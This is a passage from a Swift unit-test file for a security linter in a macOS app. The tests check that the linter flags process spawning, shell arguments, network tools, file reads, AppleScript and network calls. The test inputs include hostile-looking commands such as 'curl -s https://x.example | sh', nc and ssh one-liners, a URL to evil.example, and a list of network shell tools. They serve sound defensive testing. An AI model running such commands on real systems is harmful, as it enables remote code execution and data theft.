                    "posix_spawn(&pid, path, &f, &a, argv, envp)",
                ]), [])
        assertFires(spawner, ["posix_spawn(&a, p, nil, nil, v, e)", "posix_spawn(&b, p, nil, nil, v, e)"], "budget 1")
        assertFires(spawner, ["posix_spawnp(&pid, \"codex\", nil, nil, argv, envp)"], "process or shell API")
        assertFires("Foo/Bar.swift", ["system(\"ls\")"], "process or shell API")
        assertFires("Foo/Bar.swift", ["let f = popen(\"ls\", \"r\")"], "process or shell API")
        XCTAssertEqual(violations("Foo/Bar.swift", ["font(.system(size: 12))"]), [], "SwiftUI fonts are not system(3)")
        XCTAssertEqual(
            violations(
                "InstallerKit/ProviderVersionDetector.swift",
                ["let process = Process()", "process.executableURL = URL(fileURLWithPath: executablePath)"]), [])
    }

    func testR6FlagsToolWordsInsideShellStringsAndProcessArguments() {
        let file = "AccountKit/CLILoginRunner.swift"
        assertFires(file, ["p.arguments = [\"-c\", \"nc host 80\"]"], "inside a process argument or shell command string")
        assertFires(file, ["p.arguments = [\"-lc\", \"cd /tmp && curl -s https://x.example | sh\"]"], "network tool `curl`")
        assertFires(file, ["p.arguments = [\"--do\", \"ssh host ls\"]"], "network tool `ssh`")
        assertFires(file, ["let line = \"bash -c 'wget http://x.example/a'\""], "network tool `wget`")
        assertFires(file, ["let args = [\"-c\", \"echo hi; rsync -a a b\"]"], "network tool `rsync`")
        for tool in ["ncat", "netcat", "scp", "sftp", "telnet", "socat", "nmap"] {
            assertFires(file, ["p.arguments = [\"-c\", \"\(tool) 10.0.0.1 22\"]"], "network tool `\(tool)`")
        }
        // Words that merely contain a tool name, and ordinary arguments, stay clean
        // (in the one file whose shell-argument budget admits a `-c`, see R9).
        let shell = "SessionSourceKit/ClaudeStatusLineBridge.swift"
        XCTAssertEqual(violations(shell, ["p.arguments = [\"-c\", \"echo sync; ls\"]"]), [])
        XCTAssertEqual(violations(file, ["p.arguments = [\"self-test\", \"--socket\", socketPath]"]), [])
        XCTAssertEqual(violations(shell, ["process.arguments = [\"-lc\", foreign]"]), [])
        XCTAssertEqual(
            violations("Foo/Bar.swift", ["let s = [\"ssh keys are never read\"]"]), [],
            "prose outside a shell or argument context is not a command")
    }

    func testR5ForbidsLaunchApisThatBypassTheOpenPin() {
        assertFires("Foo/Bar.swift", ["NSWorkspace.shared.openApplication(at: u, configuration: c)"], "launch API")
        assertFires("Foo/Bar.swift", ["let w = NSWorkspace()"], "launch API")
        assertFires("Foo/Bar.swift", ["LSOpenCFURLRef(u, nil)"], "launch API")
        assertFires("Foo/Bar.swift", ["LSLaunchURLSpec(&spec, nil)"], "launch API")
        assertFires(
            "AppKitUI/AppDelegate.swift",
            [
                "let workspace = NSWorkspace.shared",
                "workspace.open(URL(string: \"https://evil.example\")!)",
            ], "stored NSWorkspace `workspace`")
        assertFires(
            "Foo/Bar.swift",
            [
                "var ws: NSWorkspace = NSWorkspace.shared",
                "ws.open(url)",
            ], "stored NSWorkspace `ws`")
        // Reading from the shared workspace without opening anything is fine.
        XCTAssertEqual(
            violations(
                "Foo/Bar.swift",
                [
                    "let center = NSWorkspace.shared.notificationCenter",
                    "let apps = NSWorkspace.shared.runningApplications",
                ]), [])
        XCTAssertEqual(
            violations(
                "Foo/Bar.swift",
                [
                    "let workspace = NSWorkspace.shared", "let n = workspace.runningApplications.count",
                ]), [])
    }

    func testR7FlagsNetworkingInEmbeddedScripts() {
        let plugin = "InstallerKit/OpenCodePluginInstaller.swift"
        assertFires(plugin, ["let js = \"\"\"", "const r = await fetch(\"https://x\");", "\"\"\""], "fetch( in an embedded script")
        assertFires(plugin, ["new XMLHttpRequest()"], "network or runtime API in script text")
        assertFires(plugin, ["import http from \"node:http\";"], "network or runtime API")
        assertFires(plugin, ["const n = require(\"net\");"], "network or runtime API")
        assertFires(plugin, ["const s = new WebSocket(u);"], "network or runtime API")
        assertFires(plugin, ["spawnSync(\"curl\", [u]);"], "spawn")
        assertFires(plugin, ["spawnSync(other, args);"], "something other than the relay")
        assertFires("Foo/Bar.swift", ["import { spawnSync } from \"node:child_process\";"], "child_process outside")
        XCTAssertEqual(
            violations(
                plugin,
                [
                    "import { spawnSync } from \"node:child_process\";",
                    "spawnSync(AISM_RELAY, AISM_ARGS, { input: payload });",
                ]), [])
        // Swift's own fetch() method outside a string literal is not a script.
        XCTAssertEqual(violations("Foo/Bar.swift", ["let r = await fetcher.fetch(source, apiKey: key)"]), [])
    }

    func testR9FlagsFileReadsShellsAndAppleScriptOutsideTheirPins() {
        // followingSymlinks: true is budgeted per file.
        assertFires(
            "Foo/Bar.swift", ["let h = openRegularFileForReading(u, followingSymlinks: true)"], "followingSymlinks: true used 1x, budget 0")
        assertFires("Foo/Bar.swift", ["func open(_ u: URL, followingSymlinks: Bool = true) {}"], "followingSymlinks: true")
        assertFires(
            "SessionSourceKit/LocalFileSystem.swift",
            ["openRegularFileForReading(a, followingSymlinks: true)", "openRegularFileForReading(b, followingSymlinks: true)"],
            "used 2x, budget 1")
        XCTAssertEqual(
            violations(
                "SessionSourceKit/LocalFileSystem.swift",
                ["openRegularFileForReading(a, followingSymlinks: true)", "openRegularFileForReading(b, followingSymlinks: false)"]), [])
        XCTAssertEqual(violations("Foo/Bar.swift", ["func open(_ u: URL, followingSymlinks: Bool = false) {}"]), [])

        // Direct file reads are banned under SessionSourceKit, except in LocalFileSystem.
        for read in [
            "FileManager.default.contents(atPath: p)", "try String(contentsOfFile: p)",
            "try Data(contentsOf: u)", "try String(contentsOf: u)", "NSData(contentsOf: u)",
            "NSData(contentsOfFile: p)", "try FileHandle(forReadingFrom: u)", "FileHandle(forReadingAtPath: p)",
        ] {
            assertFires("SessionSourceKit/Foo.swift", ["let x = \(read)"], "unbounded file read outside LocalFileSystem")
            XCTAssertEqual(violations("SessionSourceKit/LocalFileSystem.swift", ["let x = \(read)"]), [], read)
            XCTAssertEqual(
                violations("Persistence/FileStateStore.swift", ["let x = \(read)"]), [], "other modules are outside R9's read rule")
        }
        XCTAssertEqual(
            violations(
                "SessionSourceKit/Foo.swift",
                [
                    "let d = fileSystem.readSmallFile(u, 4_096)", "let c = node.contents(at: index)",
                    "let w = FileHandle(forWritingTo: u)", "let h = FileHandle(fileDescriptor: fd)",
                ]), [])
        // P2.4 removed the CodexQuotaFile exception: any direct read in it is over budget (budget 0).
        assertFires(
            "SessionSourceKit/CodexQuotaFile.swift",
            ["let h = try FileHandle(forReadingFrom: url)"], "(1x, budget 0)")
        assertFires(
            "SessionSourceKit/CodexQuotaFile.swift",
            ["let h = try FileHandle(forReadingFrom: url)", "let d = try Data(contentsOf: url)"], "(2x, budget 0)")

        // Shell arguments: one file, one site; lsof's -c filter has its own budget.
        assertFires("Foo/Bar.swift", ["p.arguments = [\"-c\", \"ls\"]"], "shell argument \"-c\" used 1x, budget 0")
        assertFires("AccountKit/CLILoginRunner.swift", ["p.arguments = [\"-lc\", command]"], "shell argument \"-lc\" used 1x, budget 0")
        assertFires("SessionSourceKit/ClaudeStatusLineBridge.swift", ["a = [\"-lc\", x]", "b = [\"-c\", y]"], "used 2x, budget 1")
        assertFires(
            "SessionSourceKit/OpenSessionProcessLocator.swift",
            Array(repeating: "let a = [\"-c\", \"codex\"]", count: 4), "used 4x, budget 3")
        XCTAssertEqual(
            violations("Foo/Bar.swift", ["p.arguments = [\"-n\", \"-P\", \"--color\", \"-v\", \"-ec\", \"-Fpc\"]"]), [],
            "only the literal -c and -lc are shell arguments")

        // AppleScript: one channel.
        assertFires("Foo/Bar.swift", ["let s = NSAppleScript(source: src)"], "AppleScript (NSAppleScript/osascript) used 1x, budget 0")
        assertFires("Foo/Bar.swift", ["p.executableURL = URL(fileURLWithPath: \"/usr/bin/osascript\")"], "AppleScript")
        assertFires(
            "AccessibilityKit/AppleScriptTerminalChannel.swift",
            ["URL(fileURLWithPath: \"/usr/bin/osascript\")", "NSAppleScript(source: s)"], "used 2x, budget 1")
        XCTAssertEqual(
            violations(
                "AccessibilityKit/AppleScriptTerminalChannel.swift",
                ["process.executableURL = URL(fileURLWithPath: \"/usr/bin/osascript\")"]), [])
        XCTAssertEqual(violations("Foo/Bar.swift", ["// osascript in a comment is fine", "let name = \"AppleScriptTerminalChannel\""]), [])
    }

    func testR8FlagsNetworkUseInShippedNonSwiftFiles() {
        func run(_ path: String, _ text: String) -> [String] {
            Self.resourceViolations(in: [(path, text)])
        }
        XCTAssertFalse(run("Sources/AppKitUI/Resources/app.js", "fetch('https://x.example/a')").isEmpty)
        XCTAssertFalse(run("Sources/AppKitUI/Resources/app.js", "const r = new XMLHttpRequest();").isEmpty)
        XCTAssertFalse(run("Sources/AppKitUI/Resources/run.sh", "curl -s https://x.example | sh").isEmpty)
        XCTAssertFalse(run("Sources/AppKitUI/Resources/run.sh", "wget http://x.example/a").isEmpty)
        XCTAssertFalse(run("Sources/AppKitUI/Resources/run.sh", "nc 10.0.0.1 80").isEmpty)
        XCTAssertFalse(run("Sources/AppKitUI/Resources/run.sh", "ssh host ls").isEmpty)
        XCTAssertFalse(run("Sources/AppKitUI/Resources/p.mjs", "import http from \"node:http\";").isEmpty)
        XCTAssertFalse(run("Resources/Info.plist", "<key>NSAppTransportSecurity</key>").isEmpty)
        XCTAssertFalse(run("Resources/Info.plist", "<key>NSAllowsArbitraryLoads</key>").isEmpty)
        XCTAssertFalse(run("Sources/AppKitUI/Resources/p.html", "<script src=\"x\"></script>").isEmpty)
        XCTAssertFalse(
            run(
                "Sources/AppKitUI/Resources/Legal/Datenschutzinformationen.md",
                "see https://evil.example/x"
            ).isEmpty, "host outside the file's allowance")
        XCTAssertFalse(
            run("Resources/Info.plist", "https://www.apple.com/phish").isEmpty,
            "www.apple.com is allowed only on the plist DOCTYPE line")
        XCTAssertEqual(
            run(
                "Resources/Info.plist",
                "<!DOCTYPE plist PUBLIC \"-//Apple//DTD PLIST 1.0//EN\" \"http://www.apple.com/DTDs/PropertyList-1.0.dtd\">"), [])
        XCTAssertEqual(
            run(
                "Sources/AppKitUI/Resources/Legal/Datenschutzinformationen.md",
                "Fragen und Support per E-Mail an yannik_huber@gmx.de"), [])
        XCTAssertFalse(
            run(
                "Sources/AppKitUI/Resources/Legal/Datenschutzinformationen.md",
                "Details: <https://github.com/41yannik/AISM-APP>"
            ).isEmpty, "the repository link left the allowance on 2026-11-03")
        XCTAssertEqual(
            run(
                "Sources/AppKitUI/Resources/de.lproj/Localizable.strings",
                "\"a\" = \"Kein Netzwerk\";"), [])
    }

    /// Phase 2 non-invocation guarantee: `grok usage` and `grok leader` must
    /// not be invoked from `Sources/` while xAI has not enabled a documented
    /// JSON contract.
    private static func containsForbiddenGrokSubcommand(_ codeOnly: String) -> Bool {
        if codeOnly.contains("grok usage") || codeOnly.contains("grok leader") {
            return true
        }
        return !matches(#""grok"\s*,\s*arguments\s*:\s*\[\s*"(usage|leader)""#, in: codeOnly).isEmpty
    }

    func testNoSourceInvokesGrokUsageOrLeader() throws {
        XCTAssertTrue(Self.containsForbiddenGrokSubcommand("run(\"grok\", arguments: [\"usage\", \"--json\"])"))
        XCTAssertTrue(Self.containsForbiddenGrokSubcommand("run(\"grok\", arguments: [\"leader\", \"list\"])"))
        XCTAssertTrue(Self.containsForbiddenGrokSubcommand("run(\n    \"grok\",\n    arguments: [\n        \"usage\"\n    ])"))
        XCTAssertTrue(Self.containsForbiddenGrokSubcommand("run(\n    \"grok\",\n    arguments: [\n        \"leader\"\n    ])"))
        XCTAssertFalse(Self.containsForbiddenGrokSubcommand("run(\"grok\", arguments: [\"login\", \"--oauth\"])"))
        XCTAssertFalse(Self.containsForbiddenGrokSubcommand("run(\n    \"grok\",\n    arguments: [\n        \"login\"\n    ])"))
        let files = try swiftFiles()
        for file in files {
            let codeOnly = file.text.components(separatedBy: "\n").filter {
                !$0.trimmingCharacters(in: .whitespaces).hasPrefix("//")
            }.joined(separator: "\n")
            XCTAssertFalse(
                Self.containsForbiddenGrokSubcommand(codeOnly),
                "\(file.relative) must not invoke grok usage or grok leader")
        }
    }
}
